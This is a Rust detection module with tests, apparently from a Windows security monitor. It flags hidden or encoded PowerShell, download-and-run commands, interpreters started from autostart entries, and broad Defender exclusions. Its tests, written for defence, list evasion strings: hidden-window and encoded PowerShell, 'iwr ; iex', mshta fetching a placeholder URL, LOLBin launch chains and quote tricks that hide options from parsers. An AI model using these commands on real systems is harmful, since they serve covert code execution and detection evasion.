//! Stateless definitions used by the rules: program names, folders, commands and exclusions.
//! Every comparison ignores case, and `/` counts as `\`.

use std::borrow::Cow;

use tripwarden_core::{ExclusionKind, WinPath};

use crate::places::{runtime_arguments, windows_arguments};
use crate::tables;

/// How many levels of quoted command lines (such as `cmd /c "..."`) are looked into.
const NESTED_COMMANDS: usize = 2;

/// User name standing for "any user" when an environment variable points into a user folder.
const ANY_USER: &str = "user";

/// The real system folders of the PC being watched.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SystemFolders {
    pub windows: String,
    pub program_files: Vec<String>,
    pub users: String,
    pub program_data: String,
}

impl Default for SystemFolders {
    fn default() -> Self {
        Self {
            windows: r"C:\Windows".into(),
            program_files: vec![r"C:\Program Files".into(), r"C:\Program Files (x86)".into()],
            users: r"C:\Users".into(),
            program_data: r"C:\ProgramData".into(),
        }
    }
}

fn components(text: &str) -> impl Iterator<Item = &str> {
    text.split(['\\', '/']).filter(|part| !part.is_empty())
}

/// Components of `path` below `folder`: empty for the folder itself, `None` outside it.
fn below<'a>(path: &'a WinPath, folder: &str) -> Option<Vec<&'a str>> {
    path.starts_with_folder(folder).then(|| {
        components(&path.text)
            .skip(components(folder).count())
            .collect()
    })
}

fn is_inside(path: &WinPath, folder: &str) -> bool {
    below(path, folder).is_some_and(|rest| !rest.is_empty())
}

/// Whether the path begins with the letter of a drive.
pub(crate) fn is_on_drive(path: &WinPath) -> bool {
    matches!(path.text.as_bytes(), [drive, b':', b'\\', ..] if drive.is_ascii_alphabetic())
}

/// Whether `path` contains `..`: what it names depends on the disk, so it is never taken to be
/// inside the folders that make a program trusted.
pub(crate) fn has_parent_step(path: &WinPath) -> bool {
    components(&path.text).any(|part| part == "..")
}

/// Whether the folders in `parts` are exactly `names`.
fn same_parts(parts: &[&str], names: &[&str]) -> bool {
    parts.len() == names.len()
        && parts
            .iter()
            .zip(names)
            .all(|(part, name)| part.eq_ignore_ascii_case(name))
}

fn listed(list: &[&str], name: &str) -> bool {
    list.iter().any(|item| item.eq_ignore_ascii_case(name))
}

fn strip_exe(name: &str) -> &str {
    // Windows drops trailing dots and spaces when it looks a file up.
    let name = name.trim_end_matches(['.', ' ']);
    let Some(stem_len) = name.len().checked_sub(4) else {
        return name;
    };
    match name.get(stem_len..) {
        Some(end) if end.eq_ignore_ascii_case(".exe") => &name[..stem_len],
        _ => name,
    }
}

/// Program name written as a path or a bare name, possibly glued to a previous command.
fn name_in(text: &str) -> &str {
    strip_exe(
        text.rsplit(['\\', '/', '&', '|', ';', '('])
            .next()
            .unwrap_or_default(),
    )
}

/// File name without the `.exe` suffix, or "" when the path names no file.
pub(crate) fn program_name(path: &WinPath) -> &str {
    path.file_name().map_or("", strip_exe)
}

pub(crate) fn is_interpreter(name: &str) -> bool {
    listed(tables::INTERPRETERS, name)
}

pub(crate) fn is_document_program(name: &str) -> bool {
    listed(tables::DOCUMENT_PROGRAMS, name)
}

pub(crate) fn is_abused_tool(name: &str) -> bool {
    listed(tables::ABUSED_TOOLS, name)
}

pub(crate) fn is_windows_name(name: &str) -> bool {
    listed(tables::WINDOWS_NAMES, name)
}

pub(crate) fn is_separator_name(name: &str) -> bool {
    listed(tables::SEPARATORS, name)
}

pub(crate) fn is_shell(name: &str) -> bool {
    listed(tables::SHELLS, name)
}

/// Programs that Windows does not survive without.
pub(crate) fn is_critical_process(name: &str) -> bool {
    listed(tables::CRITICAL_PROCESSES, name)
}

pub(crate) fn is_powershell(name: &str) -> bool {
    listed(tables::POWERSHELLS, name)
}

impl SystemFolders {
    /// Components of `path` below the Windows folder, `None` when it cannot be said to be there.
    fn below_windows<'a>(&self, path: &'a WinPath) -> Option<Vec<&'a str>> {
        (!has_parent_step(path))
            .then(|| below(path, &self.windows))
            .flatten()
    }

    /// Whether the path could name a part of Windows, which is never quarantined or stopped.
    pub(crate) fn may_be_in_windows(&self, path: &WinPath) -> bool {
        has_parent_step(path) || is_inside(path, &self.windows)
    }

    /// Inside the Windows folder but not inside `Windows\Temp`, which anyone can write to.
    pub(crate) fn in_protected_windows(&self, path: &WinPath) -> bool {
        self.below_windows(path).is_some_and(|rest| {
            !rest.is_empty() && !(rest.len() > 1 && rest[0].eq_ignore_ascii_case("Temp"))
        })
    }

    pub(crate) fn is_user_writable(&self, path: &WinPath) -> bool {
        let in_program_files =
            !has_parent_step(path) && self.program_files.iter().any(|dir| is_inside(path, dir));
        !self.in_protected_windows(path) && !in_program_files
    }

    /// Whether the program lies inside a folder that programs do not normally run from.
    pub(crate) fn is_unusual(&self, path: &WinPath) -> bool {
        let parts: Vec<&str> = components(&path.text).collect();
        let Some((_, folders)) = parts.split_last() else {
            return false;
        };
        if folders
            .windows(3)
            .any(|run| same_parts(run, &["AppData", "Local", "Temp"]))
        {
            return true;
        }
        if let [drive, first, ..] = folders
            && drive.ends_with(':')
            && (first.eq_ignore_ascii_case("Downloads")
                || first.eq_ignore_ascii_case("$Recycle.Bin"))
        {
            return true;
        }
        if self
            .below_windows(path)
            .is_some_and(|rest| rest.len() > 1 && rest[0].eq_ignore_ascii_case("Temp"))
        {
            return true;
        }
        below(path, &self.users).is_some_and(|rest| {
            (rest.len() > 1 && rest[0].eq_ignore_ascii_case("Public"))
                || (rest.len() > 2 && rest[1].eq_ignore_ascii_case("Downloads"))
        })
    }

    /// Replaces a leading environment variable with the folder it stands for.
    fn expand(&self, value: &str) -> String {
        let Some((name, rest)) = value
            .strip_prefix('%')
            .and_then(|tail| tail.split_once('%'))
        else {
            return value.into();
        };
        let user = |tail: &str| format!(r"{}\{ANY_USER}{tail}", self.users);
        let folder = match name.to_ascii_lowercase().as_str() {
            "systemdrive" => components(&self.windows).next().unwrap_or("C:").into(),
            "windir" | "systemroot" => self.windows.clone(),
            "programdata" | "allusersprofile" => self.program_data.clone(),
            "programfiles" => match self.program_files.first() {
                Some(dir) => dir.clone(),
                None => return value.into(),
            },
            "programfiles(x86)" => match self.program_files.last() {
                Some(dir) => dir.clone(),
                None => return value.into(),
            },
            "public" => format!(r"{}\Public", self.users),
            "userprofile" => user(""),
            "appdata" => user(r"\AppData\Roaming"),
            "localappdata" => user(r"\AppData\Local"),
            "temp" | "tmp" => user(r"\AppData\Local\Temp"),
            _ => return value.into(),
        };
        folder + rest
    }

    fn is_broad_path(&self, value: &str) -> bool {
        let mut text = value;
        loop {
            text = text.trim_end_matches(['\\', '/']);
            match text.strip_suffix(r"\*").or_else(|| text.strip_suffix("/*")) {
                Some(shorter) => text = shorter,
                None => break,
            }
        }
        let expanded = self.expand(text);
        let parts: Vec<&str> = components(&expanded).collect();
        match parts.as_slice() {
            [] => return false,
            ["*"] => return true,
            [drive] if drive.len() == 2 && drive.ends_with(':') => return true,
            _ => {}
        }
        // A wildcard near the root covers many folders, unless it only picks files by name.
        let after_drive = usize::from(parts[0].ends_with(':'));
        let wildcard_folder =
            parts
                .iter()
                .enumerate()
                .skip(after_drive)
                .take(3)
                .any(|(index, part)| {
                    part.contains(['*', '?']) && !(index + 1 == parts.len() && part.contains('.'))
                });
        if wildcard_folder {
            return true;
        }
        // A file pattern that matches programs is broad near the root, like any wildcard there, and
        // in every folder that is broad on its own.
        if let Some((name, folder)) = parts.split_last()
            && name.contains(['*', '?'])
            && let Some((_, extension)) = name.rsplit_once('.')
            && (extension == "*" || listed(tables::BROAD_EXTENSIONS, extension))
        {
            return folder.len() <= after_drive + 2 || self.is_broad_path(&folder.join(r"\"));
        }

        let path = WinPath::new(parts.join(r"\"));
        let is = |folder: &str| below(&path, folder).is_some_and(|rest| rest.is_empty());
        if is(&self.users)
            || is(&self.windows)
            || is(&format!(r"{}\System32", self.windows))
            || is(&self.program_data)
            || self.program_files.iter().any(|dir| is(dir))
        {
            return true;
        }
        const IN_USER_FOLDER: &[&[&str]] = &[
            &[],
            &["AppData"],
            &["AppData", "Local"],
            &["AppData", "Roaming"],
            &["AppData", "Local", "Temp"],
            &["Downloads"],
            &["Desktop"],
            &["Documents"],
        ];
        below(&path, &self.users).is_some_and(|rest| {
            rest.split_first().is_some_and(|(_, inside)| {
                IN_USER_FOLDER.iter().any(|names| same_parts(inside, names))
            })
        })
    }
}

/// Splits a command line at blanks outside quotes. A double quote opens anywhere; a single quote
/// only at the start of a token, so that apostrophes in folder names stay literal. An unterminated
/// quote runs to the end.
pub(crate) fn tokens(command: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut token = String::new();
    let mut started = false;
    let mut quote = None;
    for ch in command.chars() {
        match quote {
            Some(open) if ch == open => quote = None,
            Some(_) => token.push(ch),
            None if ch == '"' || (ch == '\'' && !started) => {
                quote = Some(ch);
                started = true;
            }
            None if ch.is_whitespace() => {
                if started {
                    tokens.push(std::mem::take(&mut token));
                    started = false;
                }
            }
            None => {
                token.push(ch);
                started = true;
            }
        }
    }
    if started {
        tokens.push(token);
    }
    tokens
}

/// One way of splitting a command line into words.
type Split = fn(&str) -> Vec<String>;

/// The ways a command line may be read: PowerShell, `cmd` and the programs they start do not
/// split one all the same way, and an option hidden by one reading may be run by another. A rule
/// about options fires when any of these shows them: [`tokens`]; the splitting of Windows, for
/// which `\"` and the third of three quotes are quotes that are text; for what `cmd` passes on as
/// written, the line without those; and, where `pwsh` may read it, the splitting of the C runtime
/// it is built with.
fn readings(command: &str, pwsh: bool) -> impl Iterator<Item = (Cow<'_, str>, Split)> {
    let quoted = command.contains(['"', '\'']);
    let text_quotes = [r#"\""#, r#"""""#];
    let escaped = text_quotes.iter().any(|quote| command.contains(quote));
    // The two only differ on two quotes in a row.
    let by_runtime = command.contains(r#""""#) && (pwsh || mentions_pwsh(command));
    [
        Some((Cow::Borrowed(command), tokens as Split)),
        quoted.then_some((Cow::Borrowed(command), windows_arguments as Split)),
        escaped.then(|| {
            let plain = text_quotes
                .iter()
                .fold(command.to_owned(), |text, quote| text.replace(quote, ""));
            (Cow::Owned(plain), tokens as Split)
        }),
        by_runtime.then_some((Cow::Borrowed(command), runtime_arguments as Split)),
    ]
    .into_iter()
    .flatten()
}

fn is_pwsh(name: &str) -> bool {
    name.eq_ignore_ascii_case("pwsh")
}

fn mentions_pwsh(text: &str) -> bool {
    let mut parts = text.as_bytes().windows(4);
    parts.any(|part| part.eq_ignore_ascii_case(b"pwsh"))
}

/// The tokens of a command that may start other programs, arranged so that each started program
/// is a token of its own followed by its arguments.
fn command_tokens(command: &str, split: Split) -> Vec<String> {
    let mut arranged = Vec::new();
    let (mut after_cmd, mut after_pcalua, mut arguments_next) = (false, false, false);
    for token in split(command) {
        let option: String = token
            .chars()
            .take(2)
            .collect::<String>()
            .to_ascii_lowercase();
        if after_cmd && (option == "/c" || option == "/k") {
            // `cmd` also takes its command glued to the option.
            arranged.push(token[..2].to_owned());
            if token.len() > 2 {
                arranged.push(token[2..].to_owned());
            }
            after_cmd = false;
        } else if after_pcalua && token.eq_ignore_ascii_case("-c") {
            // Introduces the arguments of the program `-a` names, and is not one of them.
            (after_pcalua, arguments_next) = (false, true);
        } else if std::mem::take(&mut arguments_next) {
            // All of them may be quoted together.
            arranged.extend(split(&token));
        } else {
            after_cmd |= name_in(&token).eq_ignore_ascii_case("cmd");
            after_pcalua |= name_in(&token).eq_ignore_ascii_case("pcalua");
            arranged.push(token);
        }
    }
    arranged
}

/// Removes the escape characters of PowerShell and `cmd`.
fn unescaped(text: &str) -> String {
    text.chars().filter(|ch| !matches!(ch, '`' | '^')).collect()
}

fn option_name(token: &str) -> Option<&str> {
    // `pwsh` also accepts two dashes.
    token
        .strip_prefix("--")
        .or_else(|| token.strip_prefix(['-', '/', '\u{2013}', '\u{2014}', '\u{2015}']))
}

fn is_prefix_of(name: &str, full: &str, shortest: usize) -> bool {
    name.len() >= shortest && full.starts_with(name)
}

/// Whether the option takes the following token as its value.
fn takes_value(name: &str) -> bool {
    const OPTIONS: &[(&str, usize)] = &[
        ("executionpolicy", 2),
        ("version", 1),
        ("inputformat", 3),
        ("outputformat", 1),
        ("configurationname", 3),
        ("configurationfile", 3),
        ("custompipename", 3),
        ("workingdirectory", 2),
        ("psconsolefile", 3),
        ("settingsfile", 3),
    ];
    matches!(name, "ep" | "wd" | "if" | "of")
        || OPTIONS
            .iter()
            .any(|(full, shortest)| is_prefix_of(name, full, *shortest))
}

/// What PowerShell's options hide.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
enum Hidden {
    /// The command is encoded and nothing hides the window.
    Command,
    Window,
}

/// Reads PowerShell's own options as PowerShell does and reports whether they hide the window or
/// pass an encoded command. Options end at `-Command`, `-File` or the first bare argument.
fn hidden_options(args: &[String]) -> Option<Hidden> {
    let mut found = None;
    let mut args = args.iter();
    while let Some(arg) = args.next() {
        let Some(option) = option_name(arg) else {
            break;
        };
        let (name, value) = match option.split_once(':') {
            Some((name, value)) => (name, Some(value)),
            None => (option, None),
        };
        let name = name.to_ascii_lowercase();
        if name.is_empty() {
            break;
        }
        if is_prefix_of(&name, "windowstyle", 1) {
            let value = value.or_else(|| args.next().map(String::as_str));
            let value = value.unwrap_or_default().to_ascii_lowercase();
            if value == "1" || is_prefix_of(&value, "hidden", 1) {
                return Some(Hidden::Window);
            }
        } else if name == "ec" || is_prefix_of(&name, "encodedcommand", 1) {
            // A hidden window may still be asked for after the encoded text.
            found = Some(Hidden::Command);
            if value.is_none() {
                args.next();
            }
        } else if is_prefix_of(&name, "command", 1)
            || is_prefix_of(&name, "file", 1)
            || matches!(name.as_str(), "cwa" | "commandwithargs")
        {
            break;
        } else if takes_value(&name) && value.is_none() {
            args.next();
        }
    }
    found
}

/// The arguments of a process whose program is PowerShell.
fn own_arguments(tokens: &[String]) -> &[String] {
    let Some(first) = tokens.first() else {
        return tokens;
    };
    if option_name(first).is_some() {
        return tokens;
    }
    // An unquoted program path with spaces spans several tokens.
    let last_of_path = if first.contains('\\') && !is_powershell(name_in(first)) {
        tokens
            .iter()
            .take_while(|token| !token.starts_with('-'))
            .position(|token| is_powershell(name_in(token)))
            .unwrap_or(0)
    } else {
        0
    };
    &tokens[last_of_path + 1..]
}

/// Calls `found` on every token and the tokens after it, looking into quoted command lines too,
/// and stops at the first `true`.
fn any_token(
    tokens: &[String],
    depth: usize,
    split: Split,
    found: &impl Fn(&str, &[String]) -> bool,
) -> bool {
    let mut rest = tokens;
    while let Some((token, after)) = rest.split_first() {
        if found(token, after) {
            return true;
        }
        if depth > 0
            && token.contains(char::is_whitespace)
            && any_token(&command_tokens(token, split), depth - 1, split, found)
        {
            return true;
        }
        rest = after;
    }
    false
}

/// What the options of a PowerShell process hide, in the reading that shows the most. Its command
/// line may name another program: `program` is the one that runs.
fn own_hidden(command: &str, program: &str) -> Option<Hidden> {
    readings(command, is_pwsh(program))
        .filter_map(|(text, split)| hidden_options(own_arguments(&split(&text))))
        .max()
}

/// Whether a PowerShell command hides its window or is encoded. With `powershell` the command line
/// belongs to a process of that PowerShell; otherwise it is any text, such as the command of an
/// autostart entry, and PowerShell is looked for anywhere in it.
pub(crate) fn hidden_powershell(command: &str, powershell: Option<&str>) -> bool {
    let command = unescaped(command);
    if let Some(program) = powershell {
        own_hidden(&command, program).is_some()
    } else {
        readings(&command, false).any(|(text, split)| {
            any_token(
                &command_tokens(&text, split),
                NESTED_COMMANDS,
                split,
                &|token, after| is_powershell(name_in(token)) && hidden_options(after).is_some(),
            )
        })
    }
}

/// Whether all there is to say about the command line of a process of that PowerShell is that its
/// command is encoded: no hidden window, and nothing downloaded and run in plain sight.
pub(crate) fn only_encoded(command: &str, powershell: &str) -> bool {
    own_hidden(&unescaped(command), powershell) == Some(Hidden::Command)
        && !downloads_and_runs(command)
}

fn has_word(text: &str, word: &str) -> bool {
    let in_word = |ch: char| ch.is_alphanumeric() || ch == '_' || ch == '-';
    text.match_indices(word).any(|(start, _)| {
        !text[..start].chars().next_back().is_some_and(in_word)
            && !text[start + word.len()..]
                .chars()
                .next()
                .is_some_and(in_word)
    })
}

/// Whether the same text both downloads something and runs something.
pub(crate) fn downloads_and_runs(text: &str) -> bool {
    let mut text = unescaped(text);
    text.make_ascii_lowercase();
    let mentions = |names: &[&str], aliases: &[&str]| {
        names.iter().any(|name| text.contains(name))
            || aliases.iter().any(|alias| has_word(&text, alias))
    };
    mentions(tables::DOWNLOAD_NAMES, tables::DOWNLOAD_ALIASES)
        && mentions(tables::EXECUTE_NAMES, tables::EXECUTE_ALIASES)
}

/// Whether an autostart entry runs an interpreter with a hidden command, a download that is then
/// run, or a web address handed to `mshta`, `wscript` or `cscript`.
pub(crate) fn launches_hidden_interpreter(command: &str, target: Option<&WinPath>) -> bool {
    let target = target.map_or("", program_name);
    let text = unescaped(command);
    let (mut runs_one, mut runs_powershell, mut runs_address_one) = (false, false, false);
    for (text, split) in readings(&text, false) {
        let tokens = command_tokens(&text, split);
        let first = tokens.first().map_or("", |token| name_in(token));
        let names = |list: &[&str]| {
            any_token(&tokens, NESTED_COMMANDS, split, &|token, _| {
                listed(list, name_in(token))
            })
        };
        let starts_another = listed(tables::LAUNCHERS, target) || listed(tables::LAUNCHERS, first);
        if is_interpreter(target)
            || is_interpreter(first)
            || (starts_another && names(tables::INTERPRETERS))
        {
            runs_one = true;
            runs_powershell |= names(tables::POWERSHELLS);
            runs_address_one |= names(tables::ADDRESS_INTERPRETERS);
        }
    }
    if !runs_one {
        return false;
    }
    // The command may hold only the arguments of a PowerShell target.
    let arguments_only = is_powershell(target) && !runs_powershell;
    let has_address = || {
        let lower = command.to_ascii_lowercase();
        lower.contains("http://") || lower.contains("https://")
    };
    hidden_powershell(command, None)
        || (arguments_only && hidden_powershell(command, Some(target)))
        || downloads_and_runs(command)
        || (has_address() && (listed(tables::ADDRESS_INTERPRETERS, target) || runs_address_one))
}

/// Whether a Defender exclusion leaves so much unchecked that it weakens the protection.
pub(crate) fn broad_exclusion(folders: &SystemFolders, kind: ExclusionKind, value: &str) -> bool {
    let value = value.trim_matches(|ch: char| ch.is_whitespace() || ch == '"' || ch == '\'');
    match kind {
        ExclusionKind::Path => folders.is_broad_path(value),
        ExclusionKind::Extension => {
            value.contains(['*', '?'])
                || listed(
                    tables::BROAD_EXTENSIONS,
                    value.strip_prefix('.').unwrap_or(value),
                )
        }
        ExclusionKind::Process => {
            let name = name_in(value);
            strip_exe(value) == "*"
                || is_interpreter(name)
                || is_abused_tool(name)
                || is_windows_name(name)
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn path(text: &str) -> WinPath {
        WinPath::new(text)
    }

    #[test]
    fn program_names_drop_only_the_exe_suffix() {
        for (text, name) in [
            (r"C:\Windows\System32\CMD.EXE", "CMD"),
            ("c:/office/soffice.bin", "soffice.bin"),
            ("tool.exe", "tool"),
            (r"C:\x\è.exe", "è"),
            (r"C:\x\èèè", "èèè"),
            (r"C:\x\.exe", ""),
            (r"C:\", ""),
            ("", ""),
        ] {
            assert_eq!(program_name(&path(text)), name, "{text}");
        }
    }

    #[test]
    fn names_are_recognised_ignoring_case() {
        assert!(is_interpreter("PowerShell") && is_interpreter("regsvr32"));
        assert!(is_document_program("WINWORD") && is_document_program("soffice.bin"));
        assert!(is_abused_tool("RegAsm") && !is_abused_tool("MSBuild"));
        assert!(is_windows_name("RuntimeBroker") && !is_windows_name("pwsh"));
        assert!(is_separator_name("WmiPrvSE") && is_separator_name("ChatGPT"));
        assert!(is_shell("Bash") && !is_shell("mshta"));
        assert!(is_powershell("PWSH") && !is_powershell("cmd"));
        assert!(!is_interpreter("") && !is_interpreter("cmd.exe"));
    }

    #[test]
    fn system_folders_tell_protected_from_writable() {
        let folders = SystemFolders::default();
        // path, in Windows, in protected Windows, user writable
        for (text, windows, protected, writable) in [
            (r"C:\Windows\System32\a.exe", true, true, false),
            ("c:/WINDOWS/a.exe", true, true, false),
            (r"C:\Windows\Temp\a.exe", true, false, true),
            (r"C:\Windows\Temporary\a.exe", true, true, false),
            (r"C:\Windows", false, false, true),
            (r"C:\WindowsOld\a.exe", false, false, true),
            (r"C:\Program Files\App\a.exe", false, false, false),
            (r"C:\Program Files (x86)\App\a.exe", false, false, false),
            (r"C:\Users\anna\a.exe", false, false, true),
            (r"D:\Windows\a.exe", false, false, true),
        ] {
            let path = path(text);
            assert_eq!(folders.may_be_in_windows(&path), windows, "{text}");
            assert_eq!(folders.in_protected_windows(&path), protected, "{text}");
            assert_eq!(folders.is_user_writable(&path), writable, "{text}");
        }
    }

    #[test]
    fn unusual_folders_contain_the_program() {
        let folders = SystemFolders::default();
        for text in [
            r"C:\Users\anna\AppData\Local\Temp\a.exe",
            r"E:\backup\appdata\local\temp\x\a.exe",
            r"C:\Windows\Temp\a.exe",
            r"C:\Users\zoë\Downloads\a.exe",
            "d:/downloads/a.exe",
            r"C:\Users\Public\a.exe",
            r"C:\$Recycle.Bin\S-1\a.exe",
        ] {
            assert!(folders.is_unusual(&path(text)), "{text}");
        }
        for text in [
            r"C:\Users\anna\AppData\Local\Temp",
            r"C:\Users\anna\Downloads",
            r"C:\Users\anna\docs\Downloads\a.exe",
            r"C:\Users\Public",
            r"C:\Windows\Temp",
            r"C:\dev\Downloads\a.exe",
            r"C:\Users\anna\AppData\Local\Tempo\a.exe",
            r"C:\Program Files\a.exe",
            "Downloads",
            "",
        ] {
            assert!(!folders.is_unusual(&path(text)), "{text}");
        }
    }

    #[test]
    fn configured_folders_replace_the_defaults() {
        let folders = SystemFolders {
            windows: r"D:\Win\".into(),
            program_files: vec![r"D:\Programmi".into()],
            users: r"D:\Utenti".into(),
            program_data: r"D:\Dati".into(),
        };
        assert!(folders.in_protected_windows(&path(r"D:\Win\a.exe")));
        assert!(folders.is_unusual(&path(r"D:\Win\Temp\a.exe")));
        assert!(folders.is_unusual(&path(r"D:\Utenti\Public\a.exe")));
        assert!(!folders.is_user_writable(&path(r"D:\Programmi\a.exe")));
        for value in [
            r"D:\Utenti\anna",
            "%windir%",
            "%SystemDrive%",
            "%ProgramFiles(x86)%",
        ] {
            assert!(
                broad_exclusion(&folders, ExclusionKind::Path, value),
                "{value}"
            );
        }
    }

    #[test]
    fn options_after_an_escaped_quote_are_seen() {
        for command in [
            r#"powershell.exe -WorkingDirectory x\" -w hidden -enc SQBFAFgA"#,
            r#"powershell.exe -wd x""" -w hidden"#,
            r#""C:\Program Files\PowerShell\7\pwsh.exe" -wd x\" -w hidden"#,
            r#"powershell -ExecutionPolicy x\" -enc SQBFAFgA"#,
            // Windows does not take an apostrophe as a quote.
            "powershell -wd ' -w hidden",
        ] {
            assert!(hidden_powershell(command, Some("powershell")), "{command}");
            assert!(hidden_powershell(command, None), "{command}");
            assert!(launches_hidden_interpreter(command, None), "{command}");
        }
        for command in [
            r#"cmd /c powershell -wd x\" -w hidden"#,
            r#"cmd /c "powershell -wd x\" -w hidden""#,
            r#"cmd /c "start powershell -wd x""" -w hidden""#,
        ] {
            assert!(launches_hidden_interpreter(command, None), "{command}");
        }
        assert!(only_encoded(
            r#"powershell -wd x\" -enc SQBFAFgA"#,
            "powershell"
        ));
        assert!(!only_encoded(
            r#"powershell -enc SQBFAFgA -wd x\" -w hidden"#,
            "powershell"
        ));
        // Quotes that hide nothing.
        for command in [
            r#"powershell -wd "C:\My Folder\" -File run.ps1 -w hidden"#,
            r#"powershell -Command "Write-Host \"-w hidden\"""#,
            r#"powershell -File "C:\Tools\a.ps1" -Title \"-enc\""#,
        ] {
            assert!(!hidden_powershell(command, Some("powershell")), "{command}");
        }
    }

    #[test]
    fn two_quotes_inside_quotes_are_read_as_pwsh_reads_them() {
        // For `pwsh` they are a quote of the text and the quotes stay open; for Windows they
        // also close them, and the options look quoted.
        let trick = r#"-ConfigurationName x\""a"" b\\" -w hidden -enc AAAA"#;
        for command in [
            format!("pwsh.exe {trick}"),
            format!(r#""C:\Program Files\PowerShell\7\PWSH.EXE" {trick}"#),
        ] {
            assert!(hidden_powershell(&command, Some("powershell")), "{command}");
            assert!(hidden_powershell(&command, None), "{command}");
            assert!(launches_hidden_interpreter(&command, None), "{command}");
            assert!(!only_encoded(&command, "pwsh"), "{command}");
        }
        let command = format!("cmd /c pwsh {trick}");
        assert!(launches_hidden_interpreter(&command, None), "{command}");
        // A process may be given a command line that names another program.
        let command = format!("powershell {trick}");
        assert!(hidden_powershell(&command, Some("PWSH")), "{command}");
        // The command may name only the arguments of its target.
        let target = path(r"C:\Program Files\PowerShell\7\pwsh.exe");
        assert!(launches_hidden_interpreter(trick, Some(&target)));
        // PowerShell of Windows splits as Windows does.
        let command = format!("powershell.exe {trick}");
        assert!(
            !hidden_powershell(&command, Some("powershell")),
            "{command}"
        );
        assert!(!launches_hidden_interpreter(&command, None), "{command}");
    }

    #[test]
    fn powershell_options_are_read_as_powershell_reads_them() {
        for command in [
            "powershell -WindowStyle Hidden",
            "powershell -w hidden",
            "powershell /W 1",
            "powershell -win:h",
            "powershell \u{2013}w hid",
            "powershell -nop -ep bypass -w hidden",
            "powershell -ExecutionPolicy Bypass -enc AAAA",
            "powershell -version 5.1 -e AAAA",
            "powershell -of text -EncodedCommand AAAA",
            "powershell -ec AAAA",
            "powershell -i -w hidden",
            "powershell -noexit -wd \"C:\\a b\" -w hidden",
            "powershell -ep:bypass -w hidden",
            "power^shell -w h`idden",
            r#""C:\Program Files\PowerShell\7\pwsh.exe" -w hidden"#,
            r"C:\Program Files\PowerShell\7\pwsh.exe -w hidden",
            "-w hidden",
            r#"powershell -w "hidden"#,
        ] {
            assert!(hidden_powershell(command, Some("powershell")), "{command}");
        }
        for command in [
            "",
            "-",
            "powershell",
            "powershell -",
            "powershell - -w hidden",
            "powershell -w",
            "powershell -w normal",
            "powershell -ex bypass",
            "powershell -wd hidden",
            "powershell -Command echo -w hidden",
            "powershell -c \"-enc\"",
            "powershell -com x -e y",
            "powershell -f a.ps1 -e prod",
            "powershell a.ps1 -w hidden",
            "powershell -conf name a.ps1 -enc x",
            "powershell 'ciao -w hidden",
            "powershell -è -ñ",
        ] {
            assert!(!hidden_powershell(command, Some("powershell")), "{command}");
        }
    }

    #[test]
    fn powershell_is_found_anywhere_in_other_commands() {
        for command in [
            "cmd /c powershell -w hidden",
            "cmd /c start /min pwsh.exe -enc AAAA",
            r#"cmd /c "powershell -w hidden""#,
            "cmd /c powershell -c x & powershell -w hidden",
            r"cmd /c C:\Users\o'neil\a.bat & powershell -w hidden",
        ] {
            assert!(hidden_powershell(command, None), "{command}");
        }
        for command in [
            "cmd /c tool -w hidden",
            "powershellx -w hidden",
            "",
            "\"",
            "'",
        ] {
            assert!(!hidden_powershell(command, None), "{command}");
        }
    }

    #[test]
    fn download_and_run_needs_both_in_one_text() {
        for text in [
            "DownloadString then Invoke-Expression",
            "(Net.WebClient) ... [ScriptBlock]::Create",
            "Start-BitsTransfer; Start-Process",
            "DownloadData [Reflection.Assembly]::Load",
            "iwr ; iex",
            "è;IRM|IEX",
            "Invoke-Web`Request i^ex",
        ] {
            assert!(downloads_and_runs(text), "{text}");
        }
        for text in [
            "",
            "-",
            "DownloadString only",
            "Invoke-Expression only",
            "iwrx iex",
            "iwr my-iex",
            "confirm iex",
            "iwr iex_1",
            "éiwr iex",
        ] {
            assert!(!downloads_and_runs(text), "{text}");
        }
    }

    #[test]
    fn autostart_commands_launching_hidden_interpreters() {
        let powershell = path(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe");
        let mshta = path(r"C:\Windows\System32\mshta.exe");
        let app = path(r"C:\app\app.exe");
        for (command, target) in [
            ("powershell -w hidden", None),
            (r#""C:\x y\pwsh.exe" -enc AAAA"#, None),
            ("cmd /c powershell -w hidden", None),
            ("cmd /c echo a&powershell -w hidden", None),
            ("-w hidden", Some(&powershell)),
            ("-NoProfile -enc AAAA", Some(&powershell)),
            ("cmd /c iwr ; iex", None),
            ("mshta https://example.invalid/a", None),
            ("cmd /c start wscript HTTP://example.invalid/a", None),
            ("https://example.invalid/a", Some(&mshta)),
        ] {
            assert!(launches_hidden_interpreter(command, target), "{command}");
        }
        for (command, target) in [
            ("", None),
            ("\"", None),
            ("app.exe -w hidden", Some(&app)),
            ("app.exe powershell -w hidden", None),
            ("powershell -File a.ps1", None),
            ("cmd /c echo https://example.invalid", None),
            ("mshta a.hta", None),
        ] {
            assert!(!launches_hidden_interpreter(command, target), "{command}");
        }
    }

    #[test]
    fn interpreters_are_found_behind_programs_that_start_another() {
        let hidden =
            |command: &str, target: &str| launches_hidden_interpreter(command, Some(&path(target)));
        for (command, target) in [
            (
                "conhost.exe --headless powershell -w hidden -c ok",
                r"C:\Windows\System32\conhost.exe",
            ),
            (
                r#"forfiles /p C:\Windows /m notepad.exe /c "powershell -w hidden -c ok""#,
                r"C:\Windows\System32\forfiles.exe",
            ),
            (
                "pcalua.exe -a powershell.exe -c -w hidden -c ok",
                r"C:\Windows\System32\pcalua.exe",
            ),
            (
                r#"pcalua -a powershell -c "-nop -w hidden""#,
                r"C:\Windows\System32\pcalua.exe",
            ),
            (
                "pcalua -a mshta -c http://example.invalid/a",
                r"C:\Windows\System32\pcalua.exe",
            ),
        ] {
            assert!(hidden(command, target), "{command}");
        }
        for (command, target) in [
            (
                "conhost.exe --headless app.exe -w hidden",
                r"C:\Tools\conhost.exe",
            ),
            (
                "pcalua.exe -a app.exe -c -w hidden",
                r"C:\Windows\System32\pcalua.exe",
            ),
        ] {
            assert!(!hidden(command, target), "{command}");
        }
    }

    #[test]
    fn a_command_glued_to_the_cmd_option_is_read() {
        for command in [
            "cmd /cpowershell -w hidden",
            "cmd.exe /s /cpowershell -w hidden",
            "cmd /Kpowershell.exe -enc AAAA",
            r#"cmd /c"powershell -w hidden""#,
        ] {
            assert!(launches_hidden_interpreter(command, None), "{command}");
        }
        assert!(!launches_hidden_interpreter(
            "app /cpowershell -w hidden",
            None
        ));
    }

    #[test]
